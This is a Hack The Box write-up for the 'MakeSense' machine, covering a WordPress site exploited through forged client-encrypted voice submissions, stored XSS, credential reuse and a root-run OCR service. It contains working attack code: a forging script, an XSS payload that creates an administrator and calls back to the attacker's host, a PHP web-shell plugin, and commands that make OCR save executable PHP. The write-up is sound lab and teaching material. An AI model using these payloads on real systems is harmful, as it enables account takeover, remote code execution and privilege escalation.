---
title: "Hack The Box — MakeSense"
summary: "MakeSense chains a public voice recording, forged encrypted WordPress submissions, stored XSS, credential reuse, and a root-run OCR service."
platform: "Hack The Box"
contentType: "machine"
publicationPolicy: "retired"
difficulty: "Medium"
os: "Linux"
solvedAt: 2026-12-28
publishedAt: 2026-12-28
tags:
  - wordpress
  - directory-listing
  - stored-xss
  - client-side-cryptography
  - credential-reuse
  - ocr
  - privilege-escalation
tools:
  - Nmap
  - curl
  - Python
  - ImageMagick
  - OpenSSH
cves: []
htbUrl: "https://app.hackthebox.com/machines/MakeSense"
cover: "/images/writeups/hackthebox/machines/makesense/cover.png"
coverAlt: "MakeSense machine artwork showing an octopus surrounded by an orange ring"
featured: false
draft: false
---

> This write-up documents an authorized Hack The Box Machine. The official MakeSense profile showed **Writeups Available** and an **Official Writeup** before publication. Flags, personal identifiers, lab passwords, and instance-specific addresses are omitted. Use credentials recovered from your own instance.

## Executive summary

MakeSense is a WordPress site whose voice widget performs transcription, summarization, and AES-GCM encryption in the visitor's browser. The uploads directory exposes a recording containing a WordPress login, but that recording is not required for exploitation: the public contact form creates a post ID, and a second AJAX action accepts encrypted transcription text for that ID. The encryption key is shipped to every browser. Forging that text produces stored XSS when an administrator reviews the submission. We used the administrator's session to create an admin account, uploaded a small WordPress plugin, and confirmed command execution as `www-data`.

The WordPress configuration exposed credentials reused for SSH as `walter`. Local enumeration then found a PHP OCR application listening on `127.0.0.1:8001` **as root**. It saves recognized text under a chosen filename. Supplying an image containing PHP and saving the OCR result as `.php` let the root-run PHP server execute it. Our observed proof read `/root/root.txt`; that establishes root-level code execution, although we did not open an interactive root shell.

## Target information

| Item | Value |
| --- | --- |
| Machine | MakeSense |
| Platform | [Hack The Box](https://app.hackthebox.com/machines/MakeSense) |
| Difficulty | Medium |
| Operating system | Linux |
| Public application | `https://makesense.htb/` |
| Initial web execution | `www-data` |
| SSH account | `walter` |
| Internal service | OCR on `127.0.0.1:8001` |

In the commands below, run local commands on Kali unless a section explicitly says to use the `walter` SSH session. Replace `<TARGET_IP>` and `<TUN0_IP>` with the addresses assigned to your lab. Keep recovered passwords out of shared notes and screenshots.

## Enumeration

### Services and virtual host

The full TCP scan exposed SSH and HTTPS. Ports 80 and 8001 appeared filtered from Kali; a later local check explained port 8001.

```bash
nmap -sC -sV -p- -T3 <TARGET_IP>
```

```text
22/tcp    open      ssh       OpenSSH 9.6p1 Ubuntu
80/tcp    filtered  http
443/tcp   open      ssl/http  Apache 2.4.58 (Ubuntu)
8001/tcp  filtered  unknown
```

The TLS certificate identified `makesense.htb`. Add the name to `/etc/hosts`, then inspect the site and its uploads:

```bash
echo '<TARGET_IP> makesense.htb' | sudo tee -a /etc/hosts
curl -ksS -D - https://makesense.htb/wp-content/uploads/ | head -35
```

The response was `200 OK` with `Index of /wp-content/uploads`. The `2026/01/` listing contained `voice-message.wav`:

```bash
curl -ksS https://makesense.htb/wp-content/uploads/2026/01/ |
  grep 'voice-message.wav'

curl -ksS \
  https://makesense.htb/wp-content/uploads/2026/01/voice-message.wav \
  -o voice-message.wav
```

The recording exposes a WordPress user dictating a login. The username can also be enumerated through WordPress, but the password must come from the recording if taking that route. We do not print it here. This solve used the unauthenticated AJAX path below, so transcription accuracy did not block progress.

### Inspect the browser-side flow

The page loads two relevant theme scripts:

```bash
curl -ksS \
  'https://makesense.htb/wp-content/themes/webagency/assets/js/main.js?ver=1.0' \
  -o main.js
curl -ksS \
  'https://makesense.htb/wp-content/themes/webagency/assets/js/whisper/whisper-wrapper.js?ver=1.0' \
  -o whisper-wrapper.js
rg -n 'submit_contact_form|save_voice_results|encryptPayload|ENCRYPTION_KEY' \
  main.js whisper-wrapper.js
```

`main.js` reveals `submit_contact_form` and `save_voice_results` requests to `/wp-admin/admin-ajax.php`. The first returns a `post_id`; the second submits that ID and an `encrypted_payload`. The page itself supplies the public AJAX nonce in `webagency_ajax`. `whisper-wrapper.js` contains `ENCRYPTION_KEY` and shows that encryption uses SHA-256 of that string as the AES-GCM key, followed by a 12-byte IV and base64 encoding of `IV || ciphertext || tag`. Because the key is client-visible, encryption does not prove that the text came from speech.

## Initial access

### Forge the transcription and verify stored XSS

The following script reads the current nonce and key from the site rather than hardcoding either value. It creates a contact submission, encrypts our chosen transcription in the same format as the widget, and saves it against the returned post ID. It needs Python's `requests` and `cryptography` packages.

```bash
python3 -m venv .venv
source .venv/bin/activate
python3 -m pip install requests cryptography
```

Save as `forge_voice.py`:

```python
#!/usr/bin/env python3
import base64
import hashlib
import json
import os
import re
import sys

import requests
import urllib3
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
target = 'https://makesense.htb'
attacker_ip = os.environ['KALI_IP']
mode = sys.argv[1]  # probe or admin
session = requests.Session()
session.verify = False  # The lab uses a self-signed certificate.

home = session.get(target + '/', timeout=15).text
nonce = re.search(r'"nonce":"([^"]+)"', home).group(1)
wrapper = session.get(
    target + '/wp-content/themes/webagency/assets/js/whisper/whisper-wrapper.js',
    timeout=15,
).text
key_text = re.search(r'ENCRYPTION_KEY\s*=\s*[\'\"]([^\'\"]+)', wrapper).group(1)

created = session.post(target + '/wp-admin/admin-ajax.php', data={
    'action': 'submit_contact_form',
    'nonce': nonce,
    'name': 'Voice Test',
    'email': 'voice-test@example.invalid',
    'phone': '1234567890',
    'message': 'Testing the contact and voice message processing flow.',
}, timeout=15).json()
post_id = created['data']['post_id']

if mode == 'probe':
    transcription = (
        f'<img src=x onerror="new Image().src=\'http://{attacker_ip}:8000/xss\'">'
    )
elif mode == 'admin':
    script = base64.b64encode(open('admin.js', 'rb').read()).decode()
    transcription = f'<img src=x onerror="eval(atob(\'{script}\'))">'
else:
    raise SystemExit('usage: forge_voice.py probe|admin')

plaintext = json.dumps({
    'transcription': transcription,
    'summary': 'Voice processing test',
}).encode()
key = hashlib.sha256(key_text.encode()).digest()
iv = os.urandom(12)
encrypted = base64.b64encode(iv + AESGCM(key).encrypt(iv, plaintext, None)).decode()

result = session.post(target + '/wp-admin/admin-ajax.php', data={
    'action': 'save_voice_results',
    'nonce': nonce,
    'post_id': post_id,
    'encrypted_payload': encrypted,
}, timeout=15)
print('post_id:', post_id)
print('response:', result.status_code, result.text)
```

In one terminal, listen on Kali. In a second terminal, set your current `tun0` address and submit the probe:

```bash
python3 -m http.server 8000 --bind 0.0.0.0
```

```bash
export KALI_IP='<TUN0_IP>'
python3 forge_voice.py probe
```

Both AJAX actions returned `success: true` in our run. The listener then received `GET /xss` from the target while the administrator bot reviewed the submission. A `404` from the simple HTTP server is expected: the incoming request itself is the evidence that our JavaScript executed.

### Create a WordPress administrator

The administrator's session can request `/wp-admin/user-new.php`, extract its form nonce, and create a user. Use a unique username and password for your own lab. The callback reports the resulting URL without sending any session cookie. Save this as `admin.js`, replacing `<TUN0_IP>`, `<LAB_USERNAME>`, and `<LAB_PASSWORD>`:

```javascript
(async () => {
  try {
    const page = await fetch('/wp-admin/user-new.php', { credentials: 'include' });
    const doc = new DOMParser().parseFromString(await page.text(), 'text/html');
    const nonce = doc.querySelector('[name="_wpnonce_create-user"]')?.value;
    if (!nonce) throw new Error('admin nonce not found');

    const body = new URLSearchParams({
      action: 'createuser',
      '_wpnonce_create-user': nonce,
      '_wp_http_referer': '/wp-admin/user-new.php',
      user_login: '<LAB_USERNAME>',
      email: 'lab-user@example.invalid',
      pass1: '<LAB_PASSWORD>',
      pass2: '<LAB_PASSWORD>',
      pw_weak: 'on',
      role: 'administrator',
      createuser: 'Add New User',
    });

    const result = await fetch('/wp-admin/user-new.php', {
      method: 'POST', credentials: 'include', body,
    });
    new Image().src =
      'http://<TUN0_IP>:8000/admin?status=' + result.status +
      '&url=' + encodeURIComponent(result.url);
  } catch (error) {
    new Image().src =
      'http://<TUN0_IP>:8000/error?message=' + encodeURIComponent(error.message);
  }
})();
```

With the same listener running, submit the new transcription:

```bash
python3 forge_voice.py admin
```

Our callback pointed to `users.php?update=add&id=...`, and a login at `/wp-login.php` with the newly created user succeeded. The callback's HTTP `200` alone would not have proved account creation; the redirect URL and successful login did.

### Upload a plugin and verify code execution

As the new administrator, use **Plugins → Add New → Upload Plugin**. The plugin below offers a minimal command endpoint for this lab. Save it as `ms-lab/ms-lab.php`, then package the directory:

```bash
mkdir -p ms-lab
cat > ms-lab/ms-lab.php <<'PHP'
<?php
/*
Plugin Name: MS Lab
Version: 1.0
*/
if (isset($_GET['mscmd'])) {
    header('Content-Type: text/plain');
    system($_GET['mscmd']);
    exit;
}
PHP
zip -r ms-lab.zip ms-lab
```

Upload `ms-lab.zip` through the admin page. The installed PHP file was directly reachable on this machine, even without activating the plugin:

```bash
curl -ksS -G --data-urlencode 'mscmd=id' \
  'https://makesense.htb/wp-content/plugins/ms-lab/ms-lab.php'
```

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

## Privilege escalation

### Reused WordPress credentials lead to SSH

Read only the relevant settings from `wp-config.php` through the lab command endpoint:

```bash
curl -ksS -G \
  --data-urlencode "mscmd=grep -E 'DB_USER|DB_PASSWORD' /var/www/html/wp-config.php" \
  'https://makesense.htb/wp-content/plugins/ms-lab/ms-lab.php'
```

The configuration identified `walter` and a database password. That same password worked for SSH:

```bash
ssh walter@makesense.htb
id
cat ~/user.txt
sudo -l
```

The observed UID was `1000(walter)`, and `sudo -l` granted no sudo commands. The user flag was accessible in `walter`'s home directory; its value is omitted here.

### Find the root-run OCR service

From the `walter` SSH session:

```bash
ss -lntp | grep 8001
ps auxww | grep '[p]hp -S'
```

The socket was bound to `127.0.0.1:8001`, and the process was `root` running `php -S 127.0.0.1:8001 -t /root/ocr4/`. This explains why port 8001 was inaccessible from Kali. In a **new Kali terminal**, forward it over SSH:

```bash
ssh -N -L 8001:127.0.0.1:8001 walter@makesense.htb
```

Keep the tunnel open. An unauthenticated request returned `401` with Basic realm `OCR Protected`; using the recovered `walter` password returned `200`:

```bash
curl -si http://127.0.0.1:8001/ | head -20
curl -si -u walter http://127.0.0.1:8001/ | head -30
```

The OCR page accepts a 500×200 PNG through `canvas_image`, then displays recognized text and an `ocr_id`. A save form takes that ID, a user-chosen `filename`, and `save_output`. Both POSTs must keep the same PHP session cookie. Inspect the recognized text before saving it: OCR errors in punctuation can make the PHP invalid.

### Save recognized PHP and prove root execution

ImageMagick generates an OCR-friendly image. The PHP snippet reads the root flag when the root-owned PHP server executes the saved file. It avoids embedding the flag in the article. Run this in the Kali terminal **outside** the SSH tunnel:

```bash
convert -size 500x200 xc:white \
  -fill black -font DejaVu-Sans-Mono-Bold -pointsize 22 \
  -gravity center \
  -annotate +0+0 '<?php readfile("/root/root.txt"); ?>' \
  root.png

# zsh and Bash both accept this password prompt; it avoids shell history.
printf 'OCR password: '
read -rs OCR_PASS
printf '\n'
COOKIE_JAR=$(mktemp)
PNG64=$(base64 -w0 root.png)

curl -sS -u "walter:$OCR_PASS" \
  -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
  --data-urlencode "canvas_image=data:image/png;base64,$PNG64" \
  http://127.0.0.1:8001/ -o ocr-result.html
```

Look for the rendered `output-text` and the hidden `ocr_id` in `ocr-result.html`:

```bash
rg -n -A 3 'output-text|ocr_id' ocr-result.html
```

HTML entities such as `&lt;` and `&quot;` are display escaping. In our run, the recognized text formed the intended PHP statement. If yours differs, adjust the font or text size, regenerate the image, and repeat the OCR request. Extract the **new** ID from the successful response:

```bash
OID=$(grep -oP 'name="ocr_id" value="\K[^"]+' ocr-result.html)

curl -sS -u "walter:$OCR_PASS" \
  -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
  -d "ocr_id=$OID" \
  --data-urlencode 'filename=flag.php' \
  -d 'save_output=Save' \
  http://127.0.0.1:8001/ -o save-result.html

rg -n 'Saved as:' save-result.html
curl -sS -u "walter:$OCR_PASS" \
  http://127.0.0.1:8001/saved/flag.php
```

The save response reported `Saved as: saved/flag.php`, and requesting that file returned the contents of `/root/root.txt`. A service running as root had written and executed attacker-controlled PHP. That is the privilege escalation, independent of `sudo`.

## What did not work

- The initial `-T5` full-port scan hit Nmap's retransmission cap. A calmer recheck still showed ports 80 and 8001 filtered externally; SSH and HTTPS were the useful exposed services.
- The `2026/12/` uploads folder was empty. Walking the directory listing to `2026/01/` found the relevant recording.
- `sudo -l` confirmed that `walter` had no direct sudo path. The root-owned OCR service supplied the privilege boundary instead.

## Attack path

1. Enumerate HTTPS and discover the listable WordPress uploads directory and public theme scripts.
2. Create a contact post ID and submit a forged AES-GCM voice result using the browser-exposed key.
3. Confirm stored XSS when the administrator bot requests a callback from the injected transcription.
4. Create an administrator through the bot's WordPress session, then upload a plugin for `www-data` command execution.
5. Read the WordPress configuration, reuse its password for SSH as `walter`, and tunnel to the localhost OCR service.
6. Make OCR save valid PHP as `flag.php`; the root-run PHP server executes it and proves access to root-only data.

## Lessons learned

- Treat transcripts, summaries, and all other derived content as untrusted input. Sanitize or safely render it in the administration interface.
- A key delivered to untrusted clients cannot authenticate the origin of their messages. The server needs its own authorization and validation for the voice-result workflow.
- Disable directory listing and control access to recordings that may contain sensitive speech.
- Keep database, OS, and internal-service passwords distinct. Run prototypes with the least privilege needed and never execute writable content as root.

## References

- [Hack The Box — MakeSense machine profile](https://app.hackthebox.com/machines/MakeSense)
- [WordPress Plugin Handbook](https://developer.wordpress.org/plugins/)
- [MDN: AesGcmParams](https://developer.mozilla.org/en-US/docs/Web/API/AesGcmParams)
- [PHP: Built-in web server](https://www.php.net/manual/en/features.commandline.webserver.php)
